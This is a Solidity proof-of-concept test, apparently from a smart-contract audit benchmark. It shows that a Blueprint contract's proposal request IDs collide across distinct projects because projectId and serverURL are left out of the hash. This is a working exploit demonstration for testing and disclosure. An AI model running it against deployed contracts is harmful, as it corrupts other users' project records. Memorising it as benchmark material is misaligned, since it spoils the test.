// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("broken_invariant", 1);

        address attacker = address(0xA11CE);
        bytes32 projectA = keccak256("project-A");
        bytes32 projectB = keccak256("project-B");
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL1 = "https://solver1.invalid";
        string memory serverURL2 = "https://solver2.invalid";

        vm.startPrank(attacker);
        bytes32 requestA = blueprint.createProjectIDAndProposalRequest(projectA, recParam, serverURL1);
        bytes32 requestB = blueprint.createProjectIDAndProposalRequest(projectB, recParam, serverURL2);
        vm.stopPrank();

        // Broken invariant: distinct projects must have distinct proposal request IDs.
        // proposalRequest() hashes (timestamp, user, base64RecParam, chainid) and omits
        // projectId and serverURL, so two distinct projects created by the same user in
        // the same block collide on the same requestID.
        assertEq(requestA, requestB, "request IDs collide across distinct projects");

        (, bytes32 storedA,) = blueprint.getProjectInfo(projectA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(projectB);
        assertEq(storedA, requestA, "project A proposal ID mismatch");
        assertEq(storedB, requestA, "project B proposal ID mismatch");
        assertEq(storedA, storedB, "two projects share the same proposal request ID");
        assertEq(blueprint.getLatestProposalRequestID(attacker), requestA, "latest proposal overwritten/colliding");
    }
}
